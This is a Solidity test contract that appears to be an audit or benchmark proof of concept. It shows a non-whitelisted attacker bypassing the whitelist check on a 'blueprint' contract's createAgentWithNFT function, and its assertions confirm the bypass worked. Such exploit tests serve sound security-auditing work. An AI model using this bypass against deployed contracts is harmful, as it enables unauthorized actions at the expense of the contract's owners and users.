// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xB0B);
        uint256 tokenId = 1;
        bytes32 pid = bytes32(uint256(0xBEEF));

        _prepareNft(attacker, tokenId);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "proposal",
            address(0),
            "https://example.com",
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent was not created for non-whitelisted attacker"
        );
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), 2, "NFT token was not marked used");
    }

    function _prepareNft(address attacker, uint256 tokenId) private {
        MockERC721 nft = new MockERC721();
        nft.mint(attacker, tokenId);
        blueprint.setNFTContractAddress(address(nft));
    }
}
